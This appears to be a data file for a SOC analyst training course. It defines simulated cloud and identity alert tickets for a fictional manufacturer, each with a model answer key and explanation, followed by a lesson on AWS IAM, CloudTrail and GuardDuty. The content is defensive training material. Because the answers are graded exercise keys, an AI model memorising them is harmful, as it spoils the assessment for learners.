window.SOC_addTechniques([
  { id: 'T1078.004', name: 'T1078.004 Valid Accounts: Cloud Accounts' },
  { id: 'T1530', name: 'T1530 Data from Cloud Storage' },
  { id: 'T1087.004', name: 'T1087.004 Account Discovery: Cloud Account' },
  { id: 'T1580', name: 'T1580 Cloud Infrastructure Discovery' },
  { id: 'T1098.001', name: 'T1098.001 Account Manipulation: Additional Cloud Credentials' },
  { id: 'T1110', name: 'T1110 Brute Force' },
  { id: 'T1114.003', name: 'T1114.003 Email Collection: Email Forwarding Rule' },
  { id: 'T1552.001', name: 'T1552.001 Unsecured Credentials: Credentials In Files' },
  { id: 'T1078', name: 'T1078 Valid Accounts' },
  { id: 'T1087', name: 'T1087 Account Discovery' },
  { id: 'T1098', name: 'T1098 Account Manipulation' },
  { id: 'T1110.003', name: 'T1110.003 Brute Force: Password Spraying' },
  { id: 'T1114', name: 'T1114 Email Collection' },
  { id: 'T1552', name: 'T1552 Unsecured Credentials' }
]);

window.SOC_addAlerts([
  { id: 'w8-queue', week: 8, title: 'Monday queue: cloud and identity', note: 'Monday 2027-03-01, day shift. Eight alerts from GuardDuty, Entra ID Protection, Microsoft 365 and the SIEM. Each ticket shows only what the alert saw: use its Investigate links, and check the change calendar on Monday\'s Lab page. Model answers are shown after each submission.' }
], [
{
  id: 'KST-8101', set: 'w8-queue', time: '2027-03-01 06:00 CST', source: 'SIEM correlation (Entra ID sign-in logs)', toolSeverity: 'Medium',
  title: 'MFA fatigue: 5 or more declined MFA requests for one user in an hour',
  context: [['User', 'kdunn@kestrelmfg.example (Finance)'], ['Rule', 'DR-53: ResultType 500121 with "user declined" 5 or more times for one user within 60 minutes'], ['Asset criticality', 'Standard']],
  evidence: `Times CST. Rule fired on the fifth denial.
05:40:12  192.0.2.146 (Newark, US)  OfficeHome  50074   Correct password
05:40:44  192.0.2.146               OfficeHome  500121  MFA denied; user declined the authentication
05:42:19  192.0.2.146               OfficeHome  500121  MFA denied; user declined the authentication
05:43:58  192.0.2.146               OfficeHome  500121  MFA denied; user declined the authentication
05:45:31  192.0.2.146               OfficeHome  500121  MFA denied; user declined the authentication
05:47:12  192.0.2.146               OfficeHome  500121  MFA denied; user declined the authentication
Device: none   Operating system: Linux   Browser: Chrome 121`,
  pivots: [['User contact (07:35 CST)', 'kdunn says her phone buzzed with sign-in requests before 6 a.m. and she denied every one. She cannot think of anywhere unusual she typed her password.'], ['Known good', 'kdunn signs in on KST-LT-0440 (Edge on Windows), from home on 198.51.100.52 or from the office on 203.0.113.5.']],
  links: [
    { label: 'Open kdunn in Identity Admin', tool: 'identity', scenario: 'w08-queue', user: 'kdunn' },
    { label: 'Search kdunn\'s sign-ins', tool: 'search', q: 'index=cloud sourcetype=azure:aad:signin UserPrincipalName="kdunn@kestrelmfg.example" earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | sort 0 _time | table _time, IPAddress, City, Country, ResultType, AuthStepDetail, DeviceName', datasets: ['w08-kestrel-signinlogs-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1621', 'T1110'], escalate: false },
  explain: 'Real MFA fatigue (T1621). The 50074 at 05:40:12 CST proves the attacker typed kdunn\'s correct password. Nine pushes followed, all declined, the last at 05:53:41, and 192.0.2.146 never got a ResultType 0. MFA held, so there is no session and no mailbox access: true positive, P3, closed at Tier 1 with actions. Why P3 and not the Week 1 table\'s P2 for "compromise of a standard account": at Kestrel an account counts as compromised when the attacker can use it (a session or token). Here only the password is exposed and MFA stopped every attempt, so the reset is the fix and there is no confirmed account compromise to escalate. Request a password reset and session revocation for kdunn, block 192.0.2.146, and find where the password came from: KST-8104 shows the same account answering a password spray the night before. If one push had been approved, this would be a compromised account: P2 and escalate.'
},
{
  id: 'KST-8102', set: 'w8-queue', time: '2027-03-01 07:44 CST', source: 'Entra ID Protection', toolSeverity: 'Medium',
  title: 'Impossible travel: Dallas sign-in 33 minutes after Kansas City',
  context: [['User', 'qlin@kestrelmfg.example (Finance, financial analyst)'], ['Asset criticality', 'Standard']],
  evidence: `Sign-in 1  07:02:58 CST  203.0.113.5     Kansas City, US  OfficeHome                  MFA completed
Sign-in 2  07:36:10 CST  198.51.100.251  Dallas, US       Office 365 Exchange Online  Previously satisfied
About 730 km in 33 minutes`,
  pivots: [['Manager', 'qlin has been at her desk in Kansas City all morning. No travel is booked.'], ['IP registration', '198.51.100.251 is registered to a national mobile carrier.']],
  links: [
    { label: 'Open qlin in Identity Admin', tool: 'identity', scenario: 'w08-queue', user: 'qlin' },
    { label: 'Search every sign-in from 198.51.100.251', tool: 'search', q: 'index=cloud sourcetype=azure:aad:signin IPAddress=198.51.100.251 earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | table _time, UserPrincipalName, AppDisplayName, ClientAppUsed, DeviceName, IsCompliant, AuthMethods, ResultType', datasets: ['w08-kestrel-signinlogs-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1078.004', 'T1078'], escalate: false },
  explain: 'All three Dallas sign-ins (07:36, 09:12 and 11:20 CST) come from qlin\'s own registered, compliant iPhone through the Outlook app, as token refreshes with no password typed. 198.51.100.251 is her mobile carrier\'s gateway, which geolocation places in Dallas, while she stayed in Kansas City. She did not travel, so the condition the alert describes never happened: false positive, P4. Raise a tuning request so sign-ins from compliant, registered devices on known carrier gateways are not scored as travel.'
},
{
  id: 'KST-8103', set: 'w8-queue', time: '2027-03-01 08:21 CST', source: 'GuardDuty us-east-2', toolSeverity: 'Low',
  title: 'Discovery:IAMUser/AnomalousBehavior: unusual discovery API calls by svc_audit_ro',
  context: [['Account', 'AWS 111122223333 (kestrel-prod)'], ['Principal', 'IAM user svc_audit_ro, access key AKIA4KSTP8ZWL3MCV6RQ'], ['Asset criticality', 'High (production cloud account)']],
  evidence: `Finding:         Discovery:IAMUser/AnomalousBehavior   severity 2 (Low)
Anomalous APIs:  ec2:DescribeRegions, ec2:DescribeSecurityGroups, guardduty:ListDetectors,
                 iam:GenerateCredentialReport
Remote IP:       203.0.113.5
First seen 08:00:05 CST   Last seen 08:04:55 CST   Count 73`,
  pivots: [['Prowler release notes', 'Version 4.2, installed on KST-VSCAN-01 on Friday, scans every enabled region by default instead of the home region only.']],
  links: [
    { label: 'Open GuardDuty in the Cloud Console', tool: 'cloud', scenario: 'w08-leak', view: 'gd' },
    { label: 'Search svc_audit_ro\'s calls', tool: 'search', q: 'index=cloud sourcetype=aws:cloudtrail userIdentity.userName=svc_audit_ro earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | stats count values(sourceIPAddress) AS ips values(readOnly) AS read_only values(errorCode) AS errors dc(awsRegion) AS regions BY eventSource', datasets: ['w08-kestrel-cloudtrail-admin-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1087.004', 'T1087', 'T1580'], escalate: false },
  explain: 'All 73 calls came from 203.0.113.5 with the Prowler user agent, every one was a read-only Get, List or Describe call, none failed, and they ran 08:00 to 08:04 CST, exactly as STD-014 says. What changed is scope: the upgraded Prowler now walks all ten regions, which GuardDuty had never seen this user do. Real discovery activity, authorized: benign true positive, P4. Recommend a GuardDuty suppression rule scoped to svc_audit_ro, 203.0.113.5 and this finding type, not one that hides every discovery finding.'
},
{
  id: 'KST-8104', set: 'w8-queue', time: '2027-03-01 08:47 CST', source: 'Entra ID Protection', toolSeverity: 'High',
  title: 'Password spray (risk detection) for kdunn',
  context: [['User', 'kdunn@kestrelmfg.example (Finance)'], ['Detection', 'Password spray (offline detection), user risk High'], ['Asset criticality', 'Standard']],
  evidence: `Detected:   08:47 CST Monday, for activity Sunday 22:20 to 22:33 CST
Source IP:  198.51.100.87 (Amsterdam, NL), browser sign-ins to OfficeHome
kdunn:      ResultType 50074 (Strong Authentication is required) at 22:26:40 CST Sunday`,
  pivots: [['IP reputation', '198.51.100.87 is a hosting-provider address seen in password spray campaigns against Microsoft 365 tenants this month.']],
  links: [
    { label: 'Search everything from 198.51.100.87', tool: 'search', q: 'index=cloud sourcetype=azure:aad:signin IPAddress=198.51.100.87 earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | stats count dc(UserPrincipalName) AS accounts values(UserPrincipalName) AS users BY ResultType', datasets: ['w08-kestrel-signinlogs-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' },
    { label: 'Open kdunn in Identity Admin', tool: 'identity', scenario: 'w08-queue', user: 'kdunn' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1110.003', 'T1110'], escalate: false },
  explain: '198.51.100.87 tried one password against 23 accounts in about twelve minutes (T1110.003). Twenty-two failed with 50126; only kdunn returned 50074, which means her password was right and MFA stopped the sign-in. Seven hours later a different IP used that password for the prompt flood in KST-8101: the spray is where the attacker got it. One confirmed password, no session: true positive, P3, the same actions as KST-8101 (reset, revoke, block both IPs). It is P3 rather than the table\'s P2 for the same reason as KST-8101: the password is exposed, but MFA stopped the sign-in, so the attacker never had a usable account and there is no confirmed compromise to escalate. Before closing, confirm there is no 50074 or 0 for any other user from either IP; there is none.'
},
{
  id: 'KST-8105', set: 'w8-queue', time: '2027-03-01 09:28 CST', source: 'Microsoft 365 alert policy', toolSeverity: 'Low',
  title: 'Inbox rule forwards mail to an external address',
  context: [['User', 'rfoster@kestrelmfg.example (Purchasing)'], ['Asset criticality', 'Standard']],
  evidence: `09:22:10 CST  UpdateInboxRules  rfoster@kestrelmfg.example  ClientIP 203.0.113.5
  RuleName:   Supplier updates to home
  Condition:  From address contains @heartland-castings.example
  Action:     Forward to r.foster.home@familymail.example`,
  pivots: [['User contact', 'rfoster says he wanted delivery updates from Heartland Castings on his personal phone while he is off on Friday, and did not know forwarding outside Kestrel was against policy.'], ['Policy', 'The acceptable use policy forbids automatic forwarding of company mail to personal accounts.']],
  links: [
    { label: 'Open rfoster in Identity Admin', tool: 'identity', scenario: 'w08-queue', user: 'rfoster' },
    { label: 'Search rfoster\'s sign-ins', tool: 'search', q: 'index=cloud sourcetype=azure:aad:signin UserPrincipalName="rfoster@kestrelmfg.example" earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | table _time, IPAddress, AppDisplayName, ClientAppUsed, DeviceName, IsCompliant, ResultType', datasets: ['w08-kestrel-signinlogs-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1114.003', 'T1114', 'none'], escalate: false },
  explain: 'The rule really forwards supplier mail outside Kestrel, so the alert is a true positive. Every sign of compromise is missing: the rule came from the office IP through Outlook desktop (UpdateInboxRules) right after rfoster\'s own token sign-in on his compliant laptop KST-LT-0236, every successful sign-in for him today is from the office, and the rule is plainly named. A policy violation with no compromise is P3 under the Kestrel standard. Remove the rule, send the case to his manager, and recommend blocking automatic external forwarding in the outbound mail policy. A rule named with punctuation, created from a hosting IP, that hides finance mail would be a different ticket.'
},
{
  id: 'KST-8106', set: 'w8-queue', time: '2027-03-01 09:56 CST', source: 'GuardDuty us-east-2', toolSeverity: 'High',
  title: 'Policy:S3/BucketAnonymousAccessGranted: kestrel-www-assets',
  context: [['Bucket', 'kestrel-www-assets (us-east-2)'], ['Changed by', 'IAM user adm_jsmith, console session'], ['Asset criticality', 'Low (public website images and brochures)']],
  evidence: `Finding:  Policy:S3/BucketAnonymousAccessGranted   severity 8 (High)
API:      PutBucketPolicy at 09:50:44 CST from 203.0.113.5
Bucket:   kestrel-www-assets`,
  pivots: [],
  links: [
    { label: 'Open S3 in the Cloud Console', tool: 'cloud', scenario: 'w08-leak', view: 's3' },
    { label: 'Search adm_jsmith\'s calls', tool: 'search', q: 'index=cloud sourcetype=aws:cloudtrail userIdentity.userName=adm_jsmith earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | table _time, eventName, sourceIPAddress, userIdentity.accessKeyId, additionalEventData.MFAUsed, requestParameters.bucketName, requestParameters.accessKeyId', datasets: ['w08-kestrel-cloudtrail-admin-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none'], escalate: false },
  explain: 'Jordan Smith signed in to the console from the office with MFA at 09:38 CST and replaced the bucket policy at 09:50, as REQ-5620 asked. The policy lets anyone read only objects under public/ in kestrel-www-assets, a bucket whose purpose is public web content. Anonymous read was granted on purpose: benign true positive, P4. Read the Resource line before you close: the same finding on kestrel-portal-uploads, or a policy covering the whole bucket, would be a P1.'
},
{
  id: 'KST-8107', set: 'w8-queue', time: '2027-03-01 10:13 CST', source: 'SIEM correlation (CloudTrail)', toolSeverity: 'Medium',
  title: 'Access key deactivated and deleted for privileged IAM user adm_jsmith',
  context: [['User', 'adm_jsmith (group kestrel-admins, AdministratorAccess)'], ['Rule', 'DR-52: CreateAccessKey, UpdateAccessKey or DeleteAccessKey on a member of kestrel-admins'], ['Asset criticality', 'Critical (cloud administrator)']],
  evidence: `09:40:31 CST  UpdateAccessKey  userName adm_jsmith  accessKeyId AKIA4KSTH6RVC3MWQ2LP  status Inactive
10:12:44 CST  DeleteAccessKey  userName adm_jsmith  accessKeyId AKIA4KSTH6RVC3MWQ2LP
Caller: adm_jsmith (console session ASIA4KSTM5JQW2RZD7NC) from 203.0.113.5`,
  pivots: [],
  links: [
    { label: 'Open IAM in the Cloud Console', tool: 'cloud', scenario: 'w08-leak', view: 'iam' },
    { label: 'Search adm_jsmith\'s calls', tool: 'search', q: 'index=cloud sourcetype=aws:cloudtrail userIdentity.userName=adm_jsmith earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | table _time, eventName, sourceIPAddress, userIdentity.accessKeyId, additionalEventData.MFAUsed, requestParameters.accessKeyId, requestParameters.status', datasets: ['w08-kestrel-cloudtrail-admin-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1098.001', 'T1098'], escalate: false },
  explain: 'Every detail matches CHG-2306: Jordan\'s own console session, signed in with MFA from the office, inside the change window, removing the old 2025 key AKIA4KSTH6RVC3MWQ2LP and leaving AKIA4KSTD5MQX2VLC7NE, which the inventory script used at 05:00 and 06:00 CST and which IAM still lists as Active. This is the last step of a key rotation: benign true positive, P4, cite CHG-2306. The rule exists because the same calls from an unknown IP, or a CreateAccessKey nobody asked for, are how attackers keep a way into an admin account.'
},
{
  id: 'KST-8108', set: 'w8-queue', time: '2027-03-01 11:53 CST', source: 'GuardDuty us-east-2', toolSeverity: 'Medium',
  title: 'PenTest:IAMUser/KaliLinux: API calls from a Kali Linux computer by anovak',
  context: [['User', 'IAM user anovak (Alex Novak, portal developer)'], ['Account', 'AWS 111122223333 (kestrel-prod)'], ['Asset criticality', 'High (customer portal data)']],
  evidence: `{
  "type": "PenTest:IAMUser/KaliLinux",
  "severity": 5,
  "createdAt": "2027-03-01T17:52:58Z",
  "title": "API DescribeInstances was invoked from a Kali Linux computer.",
  "resource": { "resourceType": "AccessKey",
    "accessKeyDetails": { "userName": "anovak", "accessKeyId": "AKIA4KSTQ5ZMH6XUB2DE" } },
  "service": {
    "action": { "awsApiCallAction": { "api": "DescribeInstances",
      "remoteIpDetails": { "ipAddressV4": "203.0.113.55" } } },
    "count": 17, "eventFirstSeen": "2027-03-01T17:21:08Z", "eventLastSeen": "2027-03-01T17:52:30Z" }
}`,
  pivots: [['Alex Novak (phone, 12:00 CST)', 'At his desk in Kansas City and has not run anything from Linux today. A side project he pushed to a public repository last week contained an old access key.']],
  links: [
    { label: 'Open the finding in the Cloud Console', tool: 'cloud', scenario: 'w08-leak', view: 'gd' },
    { label: 'Search anovak\'s keys', tool: 'search', q: 'index=cloud sourcetype=aws:cloudtrail userIdentity.userName=anovak earliest="03/01/2027:00:00:00" latest="03/01/2027:18:06:00" | stats count min(eventTime) AS first max(eventTime) AS last values(sourceIPAddress) AS ips BY userIdentity.accessKeyId', datasets: ['w08-kestrel-cloudtrail-2027-03-01'], earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' }
  ],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1078.004', 'T1078', 'T1552.001', 'T1552', 'T1530'], escalate: true },
  explain: 'The finding is the middle of the story. The leaked key AKIA4KSTQ5ZMH6XUB2DE was first validated at 11:03:41 CST from 203.0.113.56, and the operator at 203.0.113.55 then downloaded 37 customer files from kestrel-portal-uploads and tried to list IAM, create a user, launch instances and stop CloudTrail. Customer data has left and the key still works: true positive, P1, escalate now. Valid cloud credentials (T1078.004) found in public code (T1552.001) and used to read cloud storage (T1530). The lab tasks walk through the evidence and the containment.'
}
]);

window.SOC_WEEKS.push({
  n: 8,
  status: 'ready',
  title: 'Cloud and identity attacks; midterm',
  goal: 'Investigate a compromised cloud identity in AWS and Microsoft 365, and pass a full-length midterm.',
  objectives: ['1.1', '1.2'],
  tools: ['SOC Console', 'Kestrel Cloud Console', 'Kestrel Identity Admin', 'Kestrel Search', 'CyberChef'],
  deliverable: 'Cloud incident ticket',
  days: [
    {
      n: 1,
      title: 'AWS for the SOC',
      summary: 'Work a cloud and identity alert queue, then trace a leaked access key in the Cloud Console and Kestrel Search and contain it.',
      learn: { html: `
<p>Kestrel runs its customer portal, <code>portal.kestrelmfg.example</code>, in AWS account <code>111122223333</code> in region <code>us-east-2</code> (Ohio). Customers upload requests for quote, drawings and invoices to the S3 bucket <code>kestrel-portal-uploads</code>. There is no laptop to image and no EDR agent on the control plane. In the cloud, almost everything an attacker does is an <strong>API call</strong>, and the record of those calls is your evidence. Today you learn to read that record.</p>

<h4>The shared responsibility model</h4>
<p>The <strong>shared responsibility model</strong> splits security work between the cloud provider and the customer. AWS describes it as security <em>of</em> the cloud (theirs) and security <em>in</em> the cloud (yours).</p>
<table>
<tr><th>Layer</th><th>IaaS (EC2)</th><th>PaaS (RDS, Lambda)</th><th>SaaS (Microsoft 365)</th></tr>
<tr><td>Physical data centers, hardware, hypervisor</td><td>Provider</td><td>Provider</td><td>Provider</td></tr>
<tr><td>Guest operating system and patching</td><td>Customer</td><td>Provider</td><td>Provider</td></tr>
<tr><td>Application code and configuration</td><td>Customer</td><td>Customer</td><td>Provider (app), customer (settings)</td></tr>
<tr><td>Identities, access keys, MFA, permissions</td><td>Customer</td><td>Customer</td><td>Customer</td></tr>
<tr><td>Data and who can read it</td><td>Customer</td><td>Customer</td><td>Customer</td></tr>
<tr><td>Turning logging on and watching it</td><td>Customer</td><td>Customer</td><td>Customer</td></tr>
</table>
<p>The bottom three rows never move to the provider. Almost every real cloud breach the SOC works is a customer-side failure: a leaked key, an over-permissive policy, a public bucket, or logging that was never turned on. AWS will not tell you a developer pasted a key into a public repository unless their own scanning happens to catch it. You are expected to notice.</p>

<h4>IAM: who can do what</h4>
<p><strong>AWS Identity and Access Management (IAM)</strong> controls every API call. The pieces you will see in logs:</p>
<ul>
<li><strong>Root user:</strong> the email address that created the account. It can do everything and cannot be restricted by IAM policies inside the account. It should have MFA, no access keys, and almost no use. Any root activity is worth a look.</li>
<li><strong>IAM user:</strong> a long-lived identity for a person or a program, with an optional console password and up to two access keys. Kestrel's developer Alex Novak is the IAM user <code>anovak</code>.</li>
<li><strong>IAM group:</strong> a set of users that share policies. Groups cannot sign in.</li>
<li><strong>IAM role:</strong> an identity with no password or long-term key. Something <em>assumes</em> it and receives temporary credentials. The portal servers use the role <code>kestrel-portal-app-role</code> through an instance profile.</li>
<li><strong>Policy:</strong> a JSON document that allows or denies actions. <em>Identity-based</em> policies attach to users, groups or roles. <em>Resource-based</em> policies attach to a resource, such as an S3 bucket policy.</li>
</ul>
<p>A policy statement has an <code>Effect</code> (Allow or Deny), an <code>Action</code> (such as <code>s3:GetObject</code>), a <code>Resource</code> (an ARN, the Amazon Resource Name) and an optional <code>Condition</code>. Evaluation is simple to state: everything is denied by default, an Allow is needed to permit a call, and an explicit Deny anywhere always wins. This bucket policy statement on <code>kestrel-build-artifacts</code> denies every request that does not come from Kestrel's office egress IP:</p>
<pre class="data">{
  "Sid": "DenyOutsideKestrel",
  "Effect": "Deny",
  "Principal": "*",
  "Action": "s3:*",
  "Resource": ["arn:aws:s3:::kestrel-build-artifacts", "arn:aws:s3:::kestrel-build-artifacts/*"],
  "Condition": { "NotIpAddress": { "aws:SourceIp": "203.0.113.5/32" } }
}</pre>
<p>Even a user whose own policy allows <code>s3:GetObject</code> on that bucket is refused from any other IP. Conditions like this are why a stolen key does not always mean stolen data.</p>

<h4>Credentials and the AKIA versus ASIA rule</h4>
<p>An <strong>access key</strong> is a pair: an access key ID (public, logged everywhere) and a secret access key (never logged). The first four characters of the key ID tell you what kind of credential it is:</p>
<table>
<tr><th>Prefix</th><th>Meaning</th><th>Where it comes from</th><th>Lifetime</th></tr>
<tr><td><code>AKIA</code></td><td>Long-term access key</td><td>Created for an IAM user (or, badly, for root) with <code>CreateAccessKey</code></td><td>Until someone deactivates or deletes it</td></tr>
<tr><td><code>ASIA</code></td><td>Temporary security credentials from AWS STS</td><td>Assumed roles, instance profiles, federated and console sessions, <code>GetSessionToken</code></td><td>Minutes to hours, then expires</td></tr>
</table>
<p>Why the SOC cares: a leaked <code>AKIA</code> key works from anywhere in the world until a human disables it. A leaked <code>ASIA</code> credential expires on its own, although an attacker can do a lot in an hour. When an instance-profile <code>ASIA</code> credential is used from outside AWS, GuardDuty raises a dedicated finding for exactly that, because those credentials should only ever be used from the instance.</p>
<p>How keys leak: committed to a public code repository, printed in a CI/CD build log, baked into a container image, left in a <code>.env</code> file on a public web server, or stolen from a developer laptop's <code>~/.aws/credentials</code> file. Attackers run scanners that watch public repositories continuously, so a pushed key can be tested within minutes.</p>
<div class="callout"><strong>Analyst tip:</strong> the attacker's first call with a found key is almost always <code>sts:GetCallerIdentity</code>. It answers "whose key is this and which account?" and it needs no permissions at all, so it cannot be blocked by IAM policy. A <code>GetCallerIdentity</code> from an unfamiliar IP and an unfamiliar user agent is a strong first signal. Remember that Terraform and other legitimate tools call it too, so judge it by IP and user agent, not by name.</div>

<h4>CloudTrail: the API record</h4>
<p><strong>AWS CloudTrail</strong> records API calls made in the account, whether they came from the console, the CLI, an SDK or another AWS service. Things to know:</p>
<ul>
<li><strong>Management events</strong> are control-plane calls: creating users, launching instances, changing bucket policies, signing in. They are recorded by default and the last 90 days are viewable in <strong>Event history</strong>.</li>
<li><strong>Data events</strong> are high-volume calls on the data itself, such as S3 <code>GetObject</code> and <code>PutObject</code>, or Lambda <code>Invoke</code>. They are <strong>off by default</strong> and cost extra. Without S3 data events you can see that a bucket policy changed but not which files were downloaded.</li>
<li>A <strong>trail</strong> delivers events to an S3 bucket as JSON files, usually within about 5 minutes. A <strong>multi-region trail</strong> covers every region. An <strong>organization trail</strong>, created in the AWS Organizations management account (or a delegated administrator), logs every member account, and member accounts cannot stop or delete it.</li>
<li>IAM is a global service. IAM changes such as <code>CreateUser</code> are recorded with <code>awsRegion</code> <code>us-east-1</code>, even though Kestrel works in <code>us-east-2</code>. An analyst who filters on one region misses them.</li>
<li>Every timestamp is UTC. Kestrel is UTC-6 in winter.</li>
</ul>
<p>A CloudTrail record, trimmed:</p>
<pre class="data">{
  "eventTime": "2027-02-26T15:12:09Z",
  "eventSource": "ec2.amazonaws.com",
  "eventName": "DescribeInstances",
  "awsRegion": "us-east-2",
  "sourceIPAddress": "203.0.113.5",
  "userAgent": "aws-cli/2.15.30 md/Botocore#1.34.70 os/windows#10 md/arch#amd64 command/ec2.describe-instances",
  "userIdentity": {
    "type": "IAMUser",
    "arn": "arn:aws:iam::111122223333:user/svc_ci_deploy",
    "accessKeyId": "AKIA4KSTW7PBN2YH5TQE",
    "userName": "svc_ci_deploy"
  },
  "requestParameters": { "instancesSet": { "items": [{ "instanceId": "i-0a1b2c3d4e5f60718" }] } },
  "responseElements": null,
  "readOnly": true,
  "eventCategory": "Management"
}</pre>
<table>
<tr><th>Field</th><th>What it tells you</th></tr>
<tr><td><code>eventTime</code></td><td>When the request was made, in UTC.</td></tr>
<tr><td><code>eventSource</code></td><td>The service: <code>iam.amazonaws.com</code>, <code>s3.amazonaws.com</code>, <code>sts.amazonaws.com</code>, <code>signin.amazonaws.com</code>.</td></tr>
<tr><td><code>eventName</code></td><td>The API action, such as <code>CreateUser</code> or <code>GetObject</code>.</td></tr>
<tr><td><code>userIdentity</code></td><td>Who made the call. <code>type</code> is <code>Root</code>, <code>IAMUser</code>, <code>AssumedRole</code>, <code>AWSService</code> and so on. <code>accessKeyId</code> is the exact credential used, which is how you separate a user's legitimate key from a stolen one.</td></tr>
<tr><td><code>sourceIPAddress</code></td><td>The caller's IP. When AWS calls on your behalf it holds a service name instead, such as <code>config.amazonaws.com</code>. Calls through a VPC endpoint show a private IP and add <code>vpcEndpointId</code>.</td></tr>
<tr><td><code>userAgent</code></td><td>The tool: console, <code>aws-cli/2.x</code>, <code>Boto3</code>, Terraform. The CLI user agent often names the operating system distribution and the exact command.</td></tr>
<tr><td><code>errorCode</code> / <code>errorMessage</code></td><td>Present only when the call failed. <code>AccessDenied</code> (IAM, S3) or <code>Client.UnauthorizedOperation</code> (EC2). A burst of denials from one key is permission discovery.</td></tr>
<tr><td><code>requestParameters</code></td><td>What was asked for: the user name created, the policy ARN attached, the bucket and object key read.</td></tr>
<tr><td><code>responseElements</code></td><td>What came back for write calls, such as the new access key ID from <code>CreateAccessKey</code>. Usually null for read-only calls.</td></tr>
</table>

<h4>The events that matter most</h4>
<table>
<tr><th>eventName</th><th>Why it matters</th><th>ATT&amp;CK</th></tr>
<tr><td><code>ConsoleLogin</code></td><td>Console sign-in. <code>responseElements.ConsoleLogin</code> is Success or Failure; <code>additionalEventData.MFAUsed</code> says Yes or No. Root logins deserve a page.</td><td>T1078.004</td></tr>
<tr><td><code>GetCallerIdentity</code></td><td>Key validation and "who am I." First call with a stolen key.</td><td>T1087.004 discovery context</td></tr>
<tr><td><code>CreateUser</code>, <code>CreateLoginProfile</code></td><td>A new IAM user, and a console password for it. Classic backdoor.</td><td>T1136.003</td></tr>
<tr><td><code>CreateAccessKey</code></td><td>A new long-term key. On an existing user, it is quiet persistence.</td><td>T1098.001</td></tr>
<tr><td><code>AttachUserPolicy</code>, <code>PutUserPolicy</code></td><td>Grants permissions. Watch for <code>arn:aws:iam::aws:policy/AdministratorAccess</code>.</td><td>T1098</td></tr>
<tr><td><code>PutBucketPolicy</code>, <code>PutBucketAcl</code>, <code>DeleteBucketPublicAccessBlock</code></td><td>Can make a bucket public. Read the policy in <code>requestParameters</code> for <code>"Principal": "*"</code>.</td><td>T1530 setup</td></tr>
<tr><td><code>ListBuckets</code>, <code>ListObjects</code></td><td>Discovery of storage.</td><td>T1619</td></tr>
<tr><td><code>GetObject</code> (data event)</td><td>A file was read. <code>additionalEventData.bytesTransferredOut</code> gives the size.</td><td>T1530</td></tr>
<tr><td><code>RunInstances</code></td><td>New EC2 instances. Large instance types in unused regions usually mean crypto-mining.</td><td>T1578.002, T1496</td></tr>
<tr><td><code>StopLogging</code>, <code>DeleteTrail</code>, <code>UpdateTrail</code>, <code>PutEventSelectors</code></td><td>Blinding the SOC by stopping or narrowing CloudTrail. Always P1.</td><td>T1685.002</td></tr>
</table>

<h4>Investigating a leaked access key</h4>
<ol>
<li><strong>Pivot on the key, not the user.</strong> Filter on <code>userIdentity.accessKeyId</code>. The user may have a second, legitimate key in use from the office at the same time.</li>
<li><strong>Find first use from outside.</strong> Sort by <code>eventTime</code> and find the first record where the IP is not Kestrel's (203.0.113.5) and not a VPC address. That time bounds the exposure window.</li>
<li><strong>List every source IP and user agent</strong> for that key. Automated validators and the hands-on operator are often different IPs.</li>
<li><strong>Separate failures from successes.</strong> Denied calls show intent. Successful calls show impact.</li>
<li><strong>Measure data access.</strong> Count successful <code>GetObject</code> calls and sum <code>bytesTransferredOut</code>. This number drives breach notification decisions, so be exact.</li>
<li><strong>Check for persistence</strong> anywhere in the account during the window: <code>CreateUser</code>, <code>CreateAccessKey</code>, <code>CreateLoginProfile</code>, <code>UpdateAssumeRolePolicy</code>, new EC2 key pairs.</li>
<li><strong>Contain:</strong> set the key to Inactive (<code>UpdateAccessKey</code>), confirm the owner's workflows, then delete it and issue a new one. Remove anything the attacker created.</li>
</ol>
<p>Two ways to do step 1 on raw CloudTrail files. With <code>jq</code> on the command line:</p>
<pre class="data">jq -r '.Records[] | select(.userIdentity.accessKeyId=="AKIA4KSTW7PBN2YH5TQE")
  | [.eventTime, .eventName, .sourceIPAddress, (.errorCode // "-")] | @tsv' trail.json</pre>
<p>In Splunk with the AWS add-on, CloudTrail lands as sourcetype <code>aws:cloudtrail</code> (Kestrel keeps it in <code>index=cloud</code>):</p>
<pre class="data">index=cloud sourcetype=aws:cloudtrail userIdentity.accessKeyId=AKIA4KSTW7PBN2YH5TQE
| stats count min(eventTime) as first max(eventTime) as last values(errorCode) as errors by sourceIPAddress, eventName</pre>

<h4>GuardDuty</h4>
<p><strong>Amazon GuardDuty</strong> is AWS's managed threat detection. It analyzes CloudTrail management events, VPC Flow Logs and Route 53 DNS query logs without you collecting them yourself, and optional protection plans add S3 data events, EKS, runtime monitoring and malware scanning. It is a <strong>regional</strong> service: enable it in every region, including the ones you do not use, because those are exactly where attackers launch miners.</p>
